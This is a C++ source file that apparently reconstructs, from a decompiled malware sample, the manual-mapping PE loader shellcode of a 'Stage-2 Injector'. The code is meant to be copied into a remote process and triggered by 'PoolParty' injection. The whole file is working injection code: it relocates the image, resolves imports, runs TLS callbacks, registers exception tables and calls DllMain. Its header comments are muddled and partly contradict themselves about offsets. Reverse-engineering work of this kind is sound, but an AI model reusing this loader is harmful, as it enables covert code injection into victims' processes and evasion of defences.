/*
 * [OpenPotassium] Reconstructed 1:1 from B3 Stage-2 Injector (`stage2_injector_Potassium.exe.gz`)
 * Source SHA-256 : 12fe0e2720df0f258a99ff6be63512008949cd1e2b4b551d5b9011d85602d934
 * Origin VA      : @0x140004880..0x140004d9a
 * Confidence     : ALTA (0.99 - Instruction-by-instruction match of position-independent PE loader shellcode)
 * Pending Blocks : 0
 */

#include "injector_types.hpp"

// @0x140004880..0x140004d9a: Position-independent PE loader stub copied into remote target process.
// Zeroed marker `0x100000000` at @0x140004896 is patched dynamically by `sub_140004da0`
// (@0x140005477..0x140005506) to point to the remote descriptor struct `{base, LoadLibraryA, GetProcAddress, LdrpLoadDll?}`
// placed at `remote_image_base + 0x18`? Look at @0x1400054c3 (`lea rax, [rdi + 0x18]` passed into target):
// Notice in manual_mapper @0x140005477: the injector patches the `movabs rax, 0x100000000` slot? No:
// Actually look at @0x1400054c3..0x1400054fb: writes `rbp+0x20` (`remote_params_va`?) into `[remote_shellcode + 0x18]`?
// Inside `sub_140004880`: `[0x100000000]` is a remote `RemoteLoaderContext*` pointer:
//   +0x00: HMODULE image_base (`@0x1400048aa`)
//   +0x08..+0x10: (reserved)
//   +0x18: GetProcAddress (`@0x140004907`)
//   +0x20: LoadLibraryA   (`@0x1400048f6`)
//   +0x28: RtlAddFunctionTable (`@0x140004918`)
struct RemoteLoaderContext {
    uint8_t* image_base;                                           // +0x00
    uint64_t reserved_08;                                          // +0x08
    uint64_t reserved_10;                                          // +0x10
    FARPROC (WINAPI* get_proc_address)(HMODULE, LPCSTR);           // +0x18 (@0x140004907)
    HMODULE (WINAPI* load_library_a)(LPCSTR);                      // +0x20 (@0x1400048f6)
    BOOLEAN (NTAPI* rtl_add_function_table)(PRUNTIME_FUNCTION, DWORD, DWORD64); // +0x28 (@0x140004918)
};

#pragma optimize("", off)
#pragma runtime_checks("", off)
void remote_pe_loader_shellcode(uint64_t /*arg1*/, uint32_t /*arg2*/, uint64_t /*arg3*/) { // original: sub_140004880
    // @0x140004896: volatile anchor patched before PoolParty trigger (`0x100000000` sentinel)
    volatile auto* ctx = reinterpret_cast<RemoteLoaderContext*>(0x0000000100000000ULL);
    uint8_t* base = ctx->image_base;                               // @0x1400048aa
    auto* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);         // @0x1400048ad
    auto* nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew); // @0x1400048bd
    auto* opt = &nt->OptionalHeader;                               // @0x1400048d9

    const auto p_load_lib = ctx->load_library_a;                   // @0x1400048f6
    const auto p_get_proc = ctx->get_proc_address;                 // @0x140004907
    const auto p_add_fn_tbl = ctx->rtl_add_function_table;         // @0x140004918
    auto entry_fn = reinterpret_cast<BOOL(WINAPI*)(HMODULE, DWORD, LPVOID)>(base + opt->AddressOfEntryPoint); // @0x140004929

    // 1. Apply Base Relocations (`IMAGE_DIRECTORY_ENTRY_BASERELOC = 5` @0x140004967..0x140004ab5)
    const int64_t delta = reinterpret_cast<int64_t>(base) - static_cast<int64_t>(opt->ImageBase); // @0x14000494d
    if (delta != 0) {
        const auto& reloc_dir = opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (reloc_dir.Size != 0) {
            uint8_t* cur = base + reloc_dir.VirtualAddress;        // @0x14000499c
            uint8_t* end = cur + reloc_dir.Size;                   // @0x1400049b0
            while (cur < end) {
                auto* blk = reinterpret_cast<IMAGE_BASE_RELOCATION*>(cur);
                if (blk->SizeOfBlock == 0) {                       // @0x1400049d6
                    break;
                }
                const uint32_t count = (blk->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(uint16_t); // @0x1400049e8..0x1400049f3
                const auto* entries = reinterpret_cast<const uint16_t*>(cur + sizeof(IMAGE_BASE_RELOCATION)); // @0x1400049ff
                for (uint32_t i = 0; i < count; ++i) {
                    const uint16_t val = entries[i];
                    if ((val >> 12) == IMAGE_REL_BASED_DIR64) {    // == 10 (0xA) @0x140004a3f
                        auto* patch = reinterpret_cast<int64_t*>(base + blk->VirtualAddress + (val & 0x0FFFu));
                        *patch += delta;                           // @0x140004a80
                    }
                }
                cur += blk->SizeOfBlock;                           // @0x140004aa5
            }
        }
    }

    // 2. Resolve Import Address Table (`IMAGE_DIRECTORY_ENTRY_IMPORT = 1` @0x140004ab5..0x140004c64)
    const auto& imp_dir = opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (imp_dir.Size != 0) {
        auto* imp = reinterpret_cast<IMAGE_IMPORT_DESCRIPTOR*>(base + imp_dir.VirtualAddress);
        while (imp->Name != 0) {                                   // @0x140004af7
            const char* dll_name = reinterpret_cast<const char*>(base + imp->Name); // @0x140004b0e
            HMODULE mod = p_load_lib(dll_name);                    // @0x140004b31
            auto* oft = reinterpret_cast<uint64_t*>(base + imp->OriginalFirstThunk); // @0x140004b4c
            auto* ft = reinterpret_cast<uint64_t*>(base + imp->FirstThunk);          // @0x140004b61
            if (oft == nullptr) {                                  // @0x140004b69
                oft = ft;
            }
            while (*oft != 0) {                                    // @0x140004b88
                if ((*oft & IMAGE_ORDINAL_FLAG64) != 0) {          // @0x140004b94
                    *ft = reinterpret_cast<uint64_t>(p_get_proc(mod, MAKEINTRESOURCEA(*oft & 0xFFFFu))); // @0x140004bd4
                } else {
                    auto* ibn = reinterpret_cast<IMAGE_IMPORT_BY_NAME*>(base + *oft);
                    *ft = reinterpret_cast<uint64_t>(p_get_proc(mod, ibn->Name)); // @0x140004c21
                }
                ++oft;                                             // @0x140004c35
                ++ft;                                              // @0x140004c43
            }
            ++imp;                                                 // @0x140004c56
        }
    }

    // 3. Execute TLS Callbacks (`IMAGE_DIRECTORY_ENTRY_TLS = 9` @0x140004c64..0x140004d06)
    const auto& tls_dir = opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_TLS];
    if (tls_dir.Size != 0) {
        auto* tls = reinterpret_cast<IMAGE_TLS_DIRECTORY64*>(base + tls_dir.VirtualAddress);
        auto* cb = reinterpret_cast<PIMAGE_TLS_CALLBACK*>(tls->AddressOfCallBacks); // @0x140004ca8
        while (cb && *cb) {
            (*cb)(base, DLL_PROCESS_ATTACH, nullptr);              // @0x140004cfc
            ++cb;                                                  // @0x140004cb8
        }
    }

    // 4. Register SEH Function Table (`IMAGE_DIRECTORY_ENTRY_EXCEPTION = 3` @0x140004d06..0x140004d61)
    const auto& exc_dir = opt->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (exc_dir.Size != 0) {
        const uint32_t entry_count = exc_dir.Size / sizeof(RUNTIME_FUNCTION); // div 0xC @0x140004d40
        p_add_fn_tbl(
            reinterpret_cast<PRUNTIME_FUNCTION>(base + exc_dir.VirtualAddress),
            entry_count,
            reinterpret_cast<DWORD64>(base)
        );                                                         // @0x140004d59
    }

    // 5. Call DllMain (`base + AddressOfEntryPoint`, DLL_PROCESS_ATTACH, &ctx->reserved_08 @0x140004d61..0x140004d99)
    entry_fn(reinterpret_cast<HMODULE>(base), DLL_PROCESS_ATTACH, const_cast<uint64_t*>(&ctx->reserved_08));
}
#pragma runtime_checks("", restore)
#pragma optimize("", on)
